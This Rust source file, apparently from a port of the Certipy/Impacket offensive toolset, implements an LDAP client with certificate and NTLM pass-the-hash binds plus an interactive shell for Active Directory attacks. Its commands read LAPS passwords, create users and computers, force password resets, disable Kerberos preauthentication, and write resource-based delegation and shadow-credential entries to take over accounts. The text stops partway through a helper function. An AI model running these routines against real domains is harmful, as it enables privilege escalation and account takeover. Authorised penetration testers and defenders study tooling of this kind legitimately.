//! Schannel LDAP client and the Certipy/Impacket LDAP shell.

use crate::der::{der_ctx_explicit, der_octet_string, der_seq, encode_length, tlv};
use crate::error::{Error, Result};
use crate::ntlm::{self, NtlmSeal};
use crate::security::{Ace, SecurityDescriptor, Sid};
use crate::target::Target;
use openssl::ssl::{Ssl, SslContext, SslMethod, SslStream, SslVerifyMode};
use openssl::x509::X509;
use std::io::{BufRead, Read, Write};
use std::net::TcpStream;
use std::time::Duration;

enum LdapTransport {
    Plain(TcpStream),
    Tls(SslStream<TcpStream>),
}

impl Read for LdapTransport {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        match self {
            LdapTransport::Plain(s) => s.read(buf),
            LdapTransport::Tls(s) => s.read(buf),
        }
    }
}

impl Write for LdapTransport {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        match self {
            LdapTransport::Plain(s) => s.write(buf),
            LdapTransport::Tls(s) => s.write(buf),
        }
    }

    fn flush(&mut self) -> std::io::Result<()> {
        match self {
            LdapTransport::Plain(s) => s.flush(),
            LdapTransport::Tls(s) => s.flush(),
        }
    }
}

pub struct LdapSession {
    stream: LdapTransport,
    next_id: i32,
    pending: Vec<u8>,
    seal: Option<NtlmSeal>,
    pub default_naming_context: String,
    pub configuration_naming_context: String,
    pub domain: String,
}

impl LdapSession {
    pub fn connect_schannel(
        host: &str,
        port: u16,
        use_ssl: bool,
        user_dn: Option<&str>,
        cert_der: &[u8],
        key_der: &[u8],
        timeout: Duration,
    ) -> Result<Self> {
        let tcp = crate::connect::tcp_connect_stream(host, port, timeout)?;
        tcp.set_read_timeout(Some(timeout.max(Duration::from_secs(1))))
            .ok();
        tcp.set_write_timeout(Some(timeout.max(Duration::from_secs(1))))
            .ok();
        let cert = X509::from_der(cert_der).map_err(|e| Error::Certificate(e.to_string()))?;
        let key = openssl::pkey::PKey::private_key_from_der(key_der)
            .or_else(|_| openssl::pkey::PKey::private_key_from_pkcs8(key_der))
            .map_err(|e| Error::Certificate(e.to_string()))?;
        let mut ctx = SslContext::builder(SslMethod::tls_client())
            .map_err(|e| Error::msg(format!("TLS: {e}")))?;
        ctx.set_verify(SslVerifyMode::NONE);
        ctx.set_certificate(&cert)
            .map_err(|e| Error::Certificate(e.to_string()))?;
        ctx.set_private_key(&key)
            .map_err(|e| Error::Certificate(e.to_string()))?;
        let ssl = Ssl::new(ctx.build().as_ref()).map_err(|e| Error::msg(format!("TLS: {e}")))?;
        let stream = if use_ssl {
            eprintln!("[*] Connecting to 'ldaps://{host}:{port}'");
            let mut stream =
                SslStream::new(ssl, tcp).map_err(|e| Error::msg(format!("TLS: {e}")))?;
            stream
                .connect()
                .map_err(|e| Error::msg(format!("TLS handshake: {e}")))?;
            stream
        } else {
            eprintln!("[*] Connecting to 'ldap://{host}:{port}'");
            // STARTTLS then SASL EXTERNAL
            let mut plain = tcp;
            let start = ldap_message(
                1,
                &der_app_raw(
                    23,
                    &der_seq(&[der_ldap_oid("1.3.6.1.4.1.1466.20037")]),
                ),
            );
            plain
                .write_all(&start)
                .map_err(|e| Error::msg(format!("LDAP: {e}")))?;
            let _ = read_ber(&mut plain)?;
            let mut stream =
                SslStream::new(ssl, plain).map_err(|e| Error::msg(format!("TLS: {e}")))?;
            stream
                .connect()
                .map_err(|e| Error::msg(format!("StartTLS handshake: {e}")))?;
            if let Some(dn) = user_dn {
                eprintln!("[*] Using DN: 'dn:{dn}'");
            } else {
                eprintln!(
                    "[-] No DN specified for LDAP authentication. Try to use '--ldap-user-dn' to specify a user DN if authentication fails"
                );
            }
            let cred = user_dn.map(|dn| format!("dn:{dn}"));
            let mut auth = vec![der_ldap_oid("EXTERNAL")];
            if let Some(c) = &cred {
                auth.push(der_octet_string(c.as_bytes()));
            }
            let bind = ldap_message(
                1,
                &der_app_raw(
                    0,
                    &der_seq(&[
                        der_int(3),
                        der_octet_string(b""),
                        der_ctx_explicit(3, &der_seq(&auth)),
                    ]),
                ),
            );
            stream
                .write_all(&bind)
                .map_err(|e| Error::msg(format!("LDAP: {e}")))?;
            let _ = read_ber(&mut stream)?;
            stream
        };
        let mut session = LdapSession {
            stream: LdapTransport::Tls(stream),
            next_id: 2,
            pending: Vec::new(),
            seal: None,
            default_naming_context: String::new(),
            configuration_naming_context: String::new(),
            domain: String::new(),
        };
        let (root, _) = session.search_raw(
            "",
            0,
            "(objectClass=*)",
            &["defaultNamingContext", "configurationNamingContext"],
            None,
        )?;
        session.default_naming_context = first_attr(&root, "defaultNamingContext")
            .ok_or_else(|| Error::msg("Failed to retrieve default naming context"))?;
        session.configuration_naming_context =
            first_attr(&root, "configurationNamingContext").unwrap_or_default();
        if let Some(who) = session.whoami().ok().flatten() {
            eprintln!("[*] Authenticated to LDAP as {who}");
        }
        Ok(session)
    }

    fn msg_id(&mut self) -> i32 {
        let id = self.next_id;
        self.next_id += 1;
        id
    }

    pub fn whoami(&mut self) -> Result<Option<String>> {
        let req = ldap_message(
            self.msg_id(),
            &der_app_raw(23, &der_seq(&[der_ldap_oid("1.3.6.1.4.1.4203.1.11.3")])),
        );
        self.write_msg(&req)?;
        let resp = self.read_msg()?;
        Ok(find_octet_after_oid(&resp, b"1.3.6.1.4.1.4203.1.11.3")
            .or_else(|| utf8_printable(&resp))
            .map(|s| s.trim_matches('\0').to_string())
            .filter(|s| s.starts_with("u:") || s.starts_with("dn:")))
    }

    pub fn search(
        &mut self,
        base: &str,
        filter: &str,
        attrs: &[&str],
    ) -> Result<Vec<LdapEntry>> {
        self.search_at(base, 2, filter, attrs, false)
    }

    /// Subtree, one-level, or base search. `query_sd` asks AD for nTSecurityDescriptor.
    pub fn search_at(
        &mut self,
        base: &str,
        scope: u8,
        filter: &str,
        attrs: &[&str],
        query_sd: bool,
    ) -> Result<Vec<LdapEntry>> {
        let mut cookie = Vec::new();
        let mut all = Vec::new();
        let mut pages = 0u32;
        loop {
            let controls = ldap_controls(query_sd, &cookie);
            let (entries, next) = self.search_raw(base, scope, filter, attrs, Some(controls))?;
            all.extend(entries);
            pages += 1;
            if next.is_empty() || next == cookie || pages >= 512 || all.len() > 100_000 {
                break;
            }
            cookie = next;
        }
        Ok(all)
    }

    fn search_raw(
        &mut self,
        base: &str,
        scope: u8,
        filter: &str,
        attrs: &[&str],
        controls: Option<Vec<u8>>,
    ) -> Result<(Vec<LdapEntry>, Vec<u8>)> {
        let id = self.msg_id();
        let filter_der = parse_filter(filter)?;
        let attr_der: Vec<Vec<u8>> = attrs.iter().map(|a| der_ldap_string(a)).collect();
        let mut body = Vec::new();
        body.extend(der_ldap_string(base));
        body.extend(der_enum(scope));
        body.extend(der_enum(0));
        body.extend(der_int(0));
        body.extend(der_int(0));
        body.extend(der_bool(false));
        body.extend(filter_der);
        body.extend(der_seq(&attr_der));
        let mut msg_parts = vec![der_int(id), der_app_raw(3, &body)];
        if let Some(c) = controls {
            msg_parts.push(der_ctx_explicit(0, &c));
        }
        let msg = der_seq(&msg_parts);
        self.write_msg(&msg)?;
        let mut entries = Vec::new();
        loop {
            let frame = self.read_msg()?;
            let (_, body, _) = tlv(&frame)?;
            let fields = crate::der::seq_children(body)?;
            let op = fields.iter().find(|(t, _)| *t == 0x64 || *t == 0x65);
            let Some((tag, val)) = op else { continue };
            if *tag == 0x64 {
                if let Some(entry) = parse_search_entry(val) {
                    entries.push(entry);
                }
            } else {
                let (code, diag) = result_parts(val);
                if code != 0 {
                    let extra = if diag.is_empty() {
                        String::new()
                    } else {
                        format!(" {diag}")
                    };
                    return Err(Error::msg(format!("LDAP search failed (result {code}){extra}")));
                }
                let cookie = fields
                    .iter()
                    .find(|(t, _)| *t == 0xa0)
                    .map(|(_, v)| paging_cookie(v))
                    .unwrap_or_default();
                return Ok((entries, cookie));
            }
        }
    }

    pub fn modify(&mut self, dn: &str, changes: &[(&str, u8, Vec<Vec<u8>>)]) -> Result<()> {
        let id = self.msg_id();
        let mut chs = Vec::new();
        for (attr, op, vals) in changes {
            let values: Vec<Vec<u8>> = vals.iter().map(|v| der_octet_string(v)).collect();
            chs.push(der_seq(&[
                der_enum(*op),
                der_seq(&[der_ldap_string(attr), der_set_raw(&values)]),
            ]));
        }
        let req = der_app_raw(
            6,
            &der_seq(&[der_ldap_string(dn), der_seq(&chs)]),
        );
        self.write_msg(&ldap_message(id, &req))?;
        self.read_result()
    }

    pub fn add(&mut self, dn: &str, classes: &[&str], attrs: &[(&str, Vec<Vec<u8>>)]) -> Result<()> {
        let id = self.msg_id();
        let mut all = vec![("objectClass", classes.iter().map(|c| c.as_bytes().to_vec()).collect())];
        all.extend(attrs.iter().cloned());
        let mut seq = Vec::new();
        for (name, vals) in &all {
            let values: Vec<Vec<u8>> = vals.iter().map(|v| der_octet_string(v)).collect();
            seq.push(der_seq(&[der_ldap_string(name), der_set_raw(&values)]));
        }
        let req = der_app_raw(8, &der_seq(&[der_ldap_string(dn), der_seq(&seq)]));
        self.write_msg(&ldap_message(id, &req))?;
        self.read_result()
    }

    fn read_result(&mut self) -> Result<()> {
        let frame = self.read_msg()?;
        let (_, body, _) = tlv(&frame)?;
        let fields = crate::der::seq_children(body)?;
        let op = fields
            .iter()
            .find(|(t, _)| *t & 0xe0 == 0x60)
            .map(|(_, v)| v.as_slice())
            .unwrap_or(&[]);
        let code = result_code(op);
        if code == 0 {
            Ok(())
        } else if code == 50 {
            Err(Error::msg(
                "Could not modify object, the server reports insufficient rights",
            ))
        } else if code == 19 {
            Err(Error::msg(
                "Could not modify object, the server reports a constrained violation",
            ))
        } else {
            Err(Error::msg(format!("The server returned an error (result {code})")))
        }
    }

    pub fn dn_of_sam(&mut self, name: &str) -> Result<String> {
        let filter = format!("(sAMAccountName={})", escape_filter(name));
        let entries = self.search(
            &self.default_naming_context.clone(),
            &filter,
            &["distinguishedName"],
        )?;
        entries
            .first()
            .map(|e| e.dn.clone())
            .ok_or_else(|| Error::msg(format!("User not found in LDAP: {name}")))
    }

    /// Password or NT-hash bind (NTLM by default, SIMPLE when requested) and rootDSE.
    pub fn connect_directory(target: &Target) -> Result<Self> {
        let (host, port) = target.ldap_endpoint()?;
        eprintln!(
            "[*] Connecting to {}://{host}:{port}",
            target.ldap_scheme
        );
        let tcp = crate::connect::tcp_connect_stream(&host, port, target.timeout)?;
        tcp.set_read_timeout(Some(target.timeout.max(Duration::from_secs(1))))
            .ok();
        tcp.set_write_timeout(Some(target.timeout.max(Duration::from_secs(1))))
            .ok();
        let _ = tcp.set_nodelay(true);
        let stream = if target.ldap_scheme == "ldaps" {
            let mut ctx = SslContext::builder(SslMethod::tls_client())
                .map_err(|e| Error::msg(format!("TLS: {e}")))?;
            ctx.set_verify(SslVerifyMode::NONE);
            let ssl = Ssl::new(ctx.build().as_ref()).map_err(|e| Error::msg(format!("TLS: {e}")))?;
            let mut tls = SslStream::new(ssl, tcp).map_err(|e| Error::msg(format!("TLS: {e}")))?;
            tls.connect()
                .map_err(|e| Error::msg(format!("TLS handshake: {e}")))?;
            LdapTransport::Tls(tls)
        } else {
            LdapTransport::Plain(tcp)
        };
        let mut session = LdapSession {
            stream,
            next_id: 1,
            pending: Vec::new(),
            seal: None,
            default_naming_context: String::new(),
            configuration_naming_context: String::new(),
            domain: String::new(),
        };
        if target.username.is_empty() {
            return Err(Error::msg("username is required (-u)"));
        }
        if target.do_kerberos {
            return Err(Error::msg(
                "Kerberos LDAP bind is not implemented; authenticate with -p or --hashes",
            ));
        }
        if target.do_simple {
            session.simple_bind(target)?;
        } else {
            let signing = target.ldap_signing && target.ldap_scheme != "ldaps";
            session.ntlm_bind(target, signing)?;
        }
        session.load_root_dse()?;
        Ok(session)
    }

    fn simple_bind(&mut self, target: &Target) -> Result<()> {
        let name = if let Some(dn) = &target.ldap_user_dn {
            dn.clone()
        } else if target.domain.is_empty() {
            target.username.clone()
        } else {
            format!("{}@{}", target.username, target.domain)
        };
        let password = target.password.clone().unwrap_or_default();
        if password.is_empty() && target.hashes.is_none() {
            return Err(Error::msg("password is required (-p)"));
        }
        let id = self.msg_id();
        let mut body = Vec::new();
        body.extend(der_int(3));
        body.extend(der_ldap_string(&name));
        body.extend(context_primitive(0, password.as_bytes()));
        self.write_msg(&der_seq(&[der_int(id), der_app_raw(0, &body)]))?;
        let frame = self.read_msg()?;
        let (code, diag, _) = parse_bind_response(&frame)?;
        if code != 0 {
            return Err(Error::msg(format!(
                "LDAP simple bind failed (result {code}) {diag}"
            )));
        }
        Ok(())
    }

    fn ntlm_bind(&mut self, target: &Target, signing: bool) -> Result<()> {
        let nt_hash = parse_nt_hash(target.hashes.as_deref())?;
        if nt_hash.is_none() && target.password.as_deref().unwrap_or("").is_empty() {
            return Err(Error::msg("password is required (-p or --hashes)"));
        }
        let id = self.msg_id();
        let mut body = Vec::new();
        body.extend(der_int(3));
        body.extend(der_ldap_string(""));
        body.extend(context_primitive(9, b""));
        self.write_msg(&der_seq(&[der_int(id), der_app_raw(0, &body)]))?;
        let frame = self.read_msg()?;
        let (code, diag, creds) = parse_bind_response(&frame)?;
        if code != 0 {
            return Err(Error::msg(format!(
                "LDAP NTLM discovery failed (result {code}) {diag}"
            )));
        }
        let packages = String::from_utf8_lossy(&creds);
        if !packages.to_ascii_uppercase().contains("NTLM") {
            return Err(Error::msg(format!(
                "NTLM authentication is not available on the server ({packages})"
            )));
        }

        let neg = ntlm::negotiate(signing);
        let id = self.msg_id();
        let mut body = Vec::new();
        body.extend(der_int(3));
        body.extend(der_ldap_string("NTLM"));
        body.extend(context_primitive(10, &neg.message));
        self.write_msg(&der_seq(&[der_int(id), der_app_raw(0, &body)]))?;
        let frame = self.read_msg()?;
        let (code, diag, creds) = parse_bind_response(&frame)?;
        if code != 0 {
            return Err(Error::msg(format!(
                "LDAP NTLM negotiate failed (result {code}) {diag}"
            )));
        }
        if creds.is_empty() {
            return Err(Error::msg("server did not return an NTLM challenge"));
        }
        let challenge = ntlm::parse_challenge(&creds)?;
        let auth = ntlm::authenticate(
            &neg.message,
            neg.flags,
            &challenge,
            &target.username,
            target.password.as_deref().unwrap_or(""),
            &target.domain,
            nt_hash.as_deref(),
            None,
            "HOST",
        )?;
        let seal = if auth.flags & ntlm::NEGOTIATE_SEAL != 0 {
            Some(NtlmSeal::establish(auth.flags, &auth.exported_session_key)?)
        } else {
            None
        };

        let id = self.msg_id();
        let mut body = Vec::new();
        body.extend(der_int(3));
        body.extend(der_ldap_string(""));
        body.extend(context_primitive(11, &auth.message));
        self.write_msg(&der_seq(&[der_int(id), der_app_raw(0, &body)]))?;
        let frame = self.read_msg()?;
        let (code, diag, _) = parse_bind_response(&frame)?;
        if code != 0 {
            return Err(Error::msg(format!(
                "LDAP NTLM authentication failed (result {code}) {diag}. This is most likely due to an invalid username or password"
            )));
        }
        self.seal = seal;
        Ok(())
    }

    fn load_root_dse(&mut self) -> Result<()> {
        let (root, _) = self.search_raw(
            "",
            0,
            "(objectClass=*)",
            &[
                "defaultNamingContext",
                "configurationNamingContext",
                "ldapServiceName",
            ],
            None,
        )?;
        self.default_naming_context = first_attr(&root, "defaultNamingContext")
            .ok_or_else(|| Error::msg("Failed to retrieve default naming context"))?;
        self.configuration_naming_context = first_attr(&root, "configurationNamingContext")
            .filter(|s| !s.is_empty())
            .ok_or_else(|| Error::msg("Failed to retrieve configuration naming context"))?;
        if let Some(svc) = first_attr(&root, "ldapServiceName") {
            if let Some((_, dom)) = svc.rsplit_once('@') {
                self.domain = dom.to_string();
            }
        }
        if self.domain.is_empty() {
            self.domain = dn_to_domain(&self.default_naming_context).to_ascii_uppercase();
        }
        Ok(())
    }

    fn write_msg(&mut self, msg: &[u8]) -> Result<()> {
        let data = if let Some(seal) = self.seal.as_mut() {
            seal.wrap(msg)
        } else {
            msg.to_vec()
        };
        self.stream
            .write_all(&data)
            .map_err(|e| Error::msg(format!("LDAP: {e}")))
    }

    fn read_msg(&mut self) -> Result<Vec<u8>> {
        if self.seal.is_some() {
            if self.pending.is_empty() {
                let mut lb = [0u8; 4];
                self.stream
                    .read_exact(&mut lb)
                    .map_err(|e| Error::msg(format!("LDAP read: {e}")))?;
                let n = u32::from_be_bytes(lb) as usize;
                if n < 16 || n > 32 * 1024 * 1024 {
                    return Err(Error::msg(format!(
                        "invalid NTLM sealed LDAP frame ({n} bytes)"
                    )));
                }
                let mut buf = vec![0u8; n];
                self.stream
                    .read_exact(&mut buf)
                    .map_err(|e| Error::msg(format!("LDAP read: {e}")))?;
                let plain = self
                    .seal
                    .as_mut()
                    .ok_or_else(|| Error::msg("NTLM seal missing"))?
                    .open(&buf)?;
                self.pending = plain;
            }
            let len = ber_message_len(&self.pending)
                .ok_or_else(|| Error::msg("truncated sealed LDAP message"))?;
            if self.pending.len() < len {
                return Err(Error::msg("truncated sealed LDAP message"));
            }
            let msg = self.pending[..len].to_vec();
            self.pending.drain(..len);
            return Ok(msg);
        }
        read_ber(&mut self.stream)
    }
}

#[derive(Debug, Clone)]
pub struct LdapEntry {
    pub dn: String,
    pub attrs: Vec<(String, Vec<String>)>,
    pub raw: Vec<(String, Vec<Vec<u8>>)>,
}

pub fn run_shell(session: &mut LdapSession, input: &mut dyn BufRead) -> Result<()> {
    println!("Type help for list of commands");
    loop {
        print!("\n# ");
        let _ = std::io::stdout().flush();
        let mut line = String::new();
        if input.read_line(&mut line).is_err() || line.is_empty() {
            println!("Bye!");
            return Ok(());
        }
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        let mut parts = split_args(line);
        if parts.is_empty() {
            continue;
        }
        let cmd = parts.remove(0);
        if let Err(e) = dispatch(session, &cmd, &parts) {
            if e.to_string() == "exit" {
                println!("Bye!");
                return Ok(());
            }
            println!("{e}");
        }
    }
}

fn dispatch(session: &mut LdapSession, cmd: &str, args: &[String]) -> Result<()> {
    match cmd {
        "help" | "?" => {
            println!(
                "whoami search get_user_groups get_group_users get_laps_password\n\
                 add_user add_computer add_user_to_group change_password\n\
                 enable_account disable_account set_dontreqpreauth\n\
                 set_rbcd clear_rbcd set_shadow_creds dump start_tls exit"
            );
        }
        "exit" | "quit" => return Err(Error::msg("exit")),
        "dump" => println!("Not implemented"),
        "whoami" => match session.whoami()? {
            Some(w) => println!("{w}"),
            None => println!(""),
        },
        "start_tls" => println!("It seems you are already connected through a TLS channel."),
        "search" => {
            if args.is_empty() {
                return Err(Error::msg("A query is required."));
            }
            do_search(session, args)?;
        }
        "get_user_groups" => {
            let dn = session.dn_of_sam(args.first().map(|s| s.as_str()).unwrap_or(""))?;
            let filter = format!("(member:1.2.840.113556.1.4.1941:={})", escape_filter(&dn));
            print_entries(&session.search(&session.default_naming_context.clone(), &filter, &["name", "distinguishedName", "sAMAccountName"])?);
        }
        "get_group_users" => {
            let dn = session.dn_of_sam(args.first().map(|s| s.as_str()).unwrap_or(""))?;
            let filter = format!("(memberof:1.2.840.113556.1.4.1941:={})", escape_filter(&dn));
            print_entries(&session.search(&session.default_naming_context.clone(), &filter, &["sAMAccountName", "name"])?);
        }
        "get_laps_password" => {
            let name = args.first().map(|s| s.as_str()).unwrap_or("");
            let filter = format!("(sAMAccountName={})", escape_filter(name));
            let entries = session.search(&session.default_naming_context.clone(), &filter, &["ms-MCS-AdmPwd"])?;
            if entries.len() != 1 {
                return Err(Error::msg(format!("Error expected only one search result got {} results", entries.len())));
            }
            println!("Found Computer DN: {}", entries[0].dn);
            if let Some(pw) = first_attr(&entries, "ms-MCS-AdmPwd") {
                println!("LAPS Password: {pw}");
            } else {
                println!("Unable to Read LAPS Password for Computer");
            }
        }
        "add_user" => add_user(session, args)?,
        "add_computer" => add_computer(session, args)?,
        "add_user_to_group" => {
            if args.len() != 2 {
                return Err(Error::msg("user and group are required"));
            }
            let user_dn = session.dn_of_sam(&args[0])?;
            let group_dn = session.dn_of_sam(&args[1])?;
            session.modify(&group_dn, &[("member", 0, vec![user_dn.into_bytes()])])?;
            println!("Adding user: {} to group {} result: OK", args[0], args[1]);
        }
        "change_password" => change_password(session, args)?,
        "enable_account" => toggle_uac(session, args.first().map(|s| s.as_str()).unwrap_or(""), true)?,
        "disable_account" => toggle_uac(session, args.first().map(|s| s.as_str()).unwrap_or(""), false)?,
        "set_dontreqpreauth" => set_preauth(session, args)?,
        "clear_rbcd" => set_rbcd(session, args, true)?,
        "set_rbcd" => set_rbcd(session, args, false)?,
        "set_shadow_creds" => set_shadow(session, args)?,
        other => println!("*** Unknown syntax: {other}"),
    }
    Ok(())
}

fn do_search(session: &mut LdapSession, args: &[String]) -> Result<()> {
    let q = &args[0];
    let mut attrs = vec!["name".to_string(), "distinguishedName".to_string(), "sAMAccountName".to_string(), "objectSid".to_string()];
    for a in args.iter().skip(1) {
        attrs.push(a.clone());
    }
    let filter = format!(
        "(|(name=*{}*)(distinguishedName=*{}*)(sAMAccountName=*{}*))",
        escape_filter(q),
        escape_filter(q),
        escape_filter(q)
    );
    let refs: Vec<&str> = attrs.iter().map(|s| s.as_str()).collect();
    let entries = session.search(&session.default_naming_context.clone(), &filter, &refs)?;
    print_entries(&entries);
    Ok(())
}

fn print_entries(entries: &[LdapEntry]) {
    for e in entries {
        println!("{}", e.dn);
        for (name, vals) in &e.attrs {
            for v in vals {
                println!("    {name}: {v}");
            }
        }
    }
}

fn add_user(session: &mut LdapSession, args: &[String]) -> Result<()> {
    if args.is_empty() {
        return Err(Error::msg("A username is required."));
    }
    let user = &args[0];
    let parent = if args.len() > 1 {
        args[1].clone()
    } else {
        format!("CN=Users,{}", session.default_naming_context)
    };
    let password = random_secret(15);
    let dn = format!("CN={user},{parent}");
    let pwd = format!("\"{password}\"").encode_utf16().flat_map(|c| c.to_le_bytes()).collect::<Vec<_>>();
    println!("Attempting to create user in: {parent}");
    session.add(
        &dn,
        &["top", "person", "organizationalPerson", "user"],
        &[
            ("sAMAccountName", vec![user.as_bytes().to_vec()]),
            ("userAccountControl", vec![b"512".to_vec()]),
            ("unicodePwd", vec![pwd]),
        ],
    )?;
    println!("Adding new user with username: {user} and password: {password} result: OK");
    Ok(())
}

fn add_computer(session: &mut LdapSession, args: &[String]) -> Result<()> {
    if args.is_empty() {
        return Err(Error::msg("A computer name is required."));
    }
    let mut name = args[0].clone();
    if !name.ends_with('$') {
        name.push('$');
    }
    let password = if args.len() >= 2 && args[1] != "nospns" {
        args[1].clone()
    } else {
        random_secret(15)
    };
    let host = name.trim_end_matches('$');
    let domain = dn_to_domain(&session.default_naming_context);
    println!("Attempting to add a new computer with the name: {name}");
    println!("Inferred Domain DN: {}", session.default_naming_context);
    println!("Inferred Domain Name: {domain}");
    let dn = format!("CN={host},CN=Computers,{}", session.default_naming_context);
    println!("New Computer DN: {dn}");
    let dns = format!("{host}.{domain}");
    let spns = if args.iter().any(|a| a == "nospns") {
        vec![format!("HOST/{dns}")]
    } else {
        vec![
            format!("HOST/{host}"),
            format!("HOST/{dns}"),
            format!("RestrictedKrbHost/{host}"),
            format!("RestrictedKrbHost/{dns}"),
        ]
    };
    let pwd = format!("\"{password}\"").encode_utf16().flat_map(|c| c.to_le_bytes()).collect::<Vec<_>>();
    let spn_vals: Vec<Vec<u8>> = spns.iter().map(|s| s.as_bytes().to_vec()).collect();
    session.add(
        &dn,
        &["top", "person", "organizationalPerson", "user", "computer"],
        &[
            ("sAMAccountName", vec![name.as_bytes().to_vec()]),
            ("dnsHostName", vec![dns.as_bytes().to_vec()]),
            ("userAccountControl", vec![b"4096".to_vec()]),
            ("servicePrincipalName", spn_vals),
            ("unicodePwd", vec![pwd]),
        ],
    )?;
    println!("Adding new computer with username: {name} and password: {password} result: OK");
    Ok(())
}

fn change_password(session: &mut LdapSession, args: &[String]) -> Result<()> {
    if args.is_empty() || args.len() > 2 {
        return Err(Error::msg("Error expected a username and an optional password argument."));
    }
    let dn = session.dn_of_sam(&args[0])?;
    println!("Got User DN: {dn}");
    let password = if args.len() == 2 { args[1].clone() } else { random_secret(15) };
    println!("Attempting to set new password of: {password}");
    let pwd = format!("\"{password}\"").encode_utf16().flat_map(|c| c.to_le_bytes()).collect::<Vec<_>>();
    session.modify(&dn, &[("unicodePwd", 2, vec![pwd])])?;
    println!("Password changed successfully!");
    Ok(())
}

fn toggle_uac(session: &mut LdapSession, name: &str, enable: bool) -> Result<()> {
    let filter = format!("(sAMAccountName={})", escape_filter(name));
    let base = session.default_naming_context.clone();
    let entries = session.search(&base, &filter, &["userAccountControl"])?;
    if entries.len() != 1 {
        return Err(Error::msg(format!("Error expected only one search result got {} results", entries.len())));
    }
    let current: u32 = first_attr(&entries, "userAccountControl").unwrap_or_default().parse().unwrap_or(0);
    println!("Original userAccountControl: {current}");
    let updated = if enable { current & !2 } else { current | 2 };
    session.modify(&entries[0].dn, &[("userAccountControl", 2, vec![updated.to_string().into_bytes()])])?;
    println!("Updated userAccountControl attribute successfully");
    Ok(())
}

fn set_preauth(session: &mut LdapSession, args: &[String]) -> Result<()> {
    if args.len() != 2 {
        return Err(Error::msg("Username (SAMAccountName) and true/false flag required (e.g. jsmith true)."));
    }
    let flag = match args[1].to_ascii_lowercase().as_str() {
        "true" => true,
        "false" => false,
        _ => return Err(Error::msg("The specified flag must be either true or false")),
    };
    let filter = format!("(sAMAccountName={})", escape_filter(&args[0]));
    let base = session.default_naming_context.clone();
    let entries = session.search(&base, &filter, &["userAccountControl"])?;
    if entries.len() != 1 {
        return Err(Error::msg(format!("Error expected only one search result got {} results", entries.len())));
    }
    let current: u32 = first_attr(&entries, "userAccountControl").unwrap_or_default().parse().unwrap_or(0);
    println!("Original userAccountControl: {current}");
    let updated = if flag { current | 4194304 } else { current & !4194304 };
    println!("Updated userAccountControl: {updated}");
    session.modify(&entries[0].dn, &[("userAccountControl", 2, vec![updated.to_string().into_bytes()])])?;
    println!("Updated userAccountControl attribute successfully");
    Ok(())
}

fn set_rbcd(session: &mut LdapSession, args: &[String], clear: bool) -> Result<()> {
    if clear {
        if args.len() != 1 {
            return Err(Error::msg("computer name required"));
        }
        let filter = format!("(sAMAccountName={})", escape_filter(&args[0]));
        let base = session.default_naming_context.clone();
        let entries = session.search(&base, &filter, &["objectSid"])?;
        if entries.len() != 1 {
            return Err(Error::msg("Error expected only one search result"));
        }
        println!("Found Target DN: {}", entries[0].dn);
        let sd = empty_admin_sd()?;
        session.modify(&entries[0].dn, &[("msDS-AllowedToActOnBehalfOfOtherIdentity", 2, vec![sd.to_bytes()])])?;
        println!("Delegation rights cleared successfully!");
        return Ok(());
    }
    if args.len() != 2 {
        return Err(Error::msg("Error expecting target and grantee names for RBCD attack."));
    }
    let base = session.default_naming_context.clone();
    let target = session.search(&base, &format!("(sAMAccountName={})", escape_filter(&args[0])), &["objectSid"])?;
    if target.len() != 1 {
        return Err(Error::msg("Error expected only one search result"));
    }
    println!("Found Target DN: {}", target[0].dn);
    let grantee = session.search(&base, &format!("(sAMAccountName={})", escape_filter(&args[1])), &["objectSid"])?;
    if grantee.len() != 1 {
        return Err(Error::msg("Error expected only one search result"));
    }
    println!("Found Grantee DN: {}", grantee[0].dn);
    let sid = first_attr(&grantee, "objectSid").unwrap_or_default();
    let mut sd = empty_admin_sd()?;
    if let Ok(parsed) = Sid::parse(&sid) {
        sd.aces.push(Ace::access_allowed(parsed, 983551));
    }
    session.modify(&target[0].dn, &[("msDS-AllowedToActOnBehalfOfOtherIdentity", 2, vec![sd.to_bytes()])])?;
    println!("Delegation rights modified successfully!");
    println!("{} can now impersonate users on {} via S4U2Proxy", args[1], args[0]);
    Ok(())
}

fn set_shadow(session: &mut LdapSession, args: &[String]) -> Result<()> {
    if args.len() != 1 {
        return Err(Error::msg("Error expecting target name for shadow credentials attack."));
    }
    let base = session.default_naming_context.clone();
    let entries = session.search(&base, &format!("(sAMAccountName={})", escape_filter(&args[0])), &["objectSid", "msDS-KeyCredentialLink"])?;
    if entries.len() != 1 {
        return Err(Error::msg("Error expected only one search result"));
    }
    println!("Found Target DN: {}", entries[0].dn);
    let spec = crate::certificate::ForgeSpec {
        ca_cert_der: None,
        ca_key_der: None,
        upn: None,
        dns: None,
        sid: None,
        subject: Some(&args[0]),
        key_size: 2048,
        validity_days: 365,
        pfx_password: None,
    };
    let (_pfx, _cert, key) = crate::certificate::forge(spec)?;
    let (n, e) = crate::shadow::rsa_ne_from_private_der(&key)?;
    let kc = crate::shadow::encode_key_credential(&n, &e, &entries[0].dn, None)?;
    println!("KeyCredential generated with DeviceID: {}", hex::encode(kc.device_id));
    let mut values: Vec<Vec<u8>> = entries[0]
        .raw
        .iter()
        .find(|(n, _)| n.eq_ignore_ascii_case("msDS-KeyCredentialLink"))
        .map(|(_, v)| v.clone())
        .unwrap_or_default();
    println!("Found {} existing KeyCredential(s)", values.len());
    values.push(kc.dn_with_binary.into_bytes());
    session.modify(&entries[0].dn, &[("msDS-KeyCredentialLink", 2, values)])?;
    println!("Shadow credentials successfully added!");
    Ok(())
}

fn empty_admin_sd() -> Result<SecurityDescriptor> {
    let owner = Sid::parse("S-1-5-32-544")?;
    Ok(SecurityDescriptor {
        owner: owner.clone(),
        group: owner,
        aces: Vec::new(),
    })
}

fn first_attr(entries: &[LdapEntry], name: &str) -> Option<String> {
    entries.iter().find_map(|e| {
        e.attrs
            .iter()
            .find(|(n, _)| n.eq_ignore_ascii_case(name))
            .and_then(|(_, v)| v.first().cloned())
    })
}

fn dn_to_domain(dn: &str) -> String {
    dn.split(',')
        .filter_map(|p| p.trim().strip_prefix("DC=").or_else(|| p.trim().strip_prefix("dc=")))
        .collect::<Vec<_>>()
        .join(".")
}

fn random_secret(n: usize) -> String {
    const ABC: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    let mut out = String::new();
    let mut buf = vec![0u8; n];
    openssl::rand::rand_bytes(&mut buf).ok();
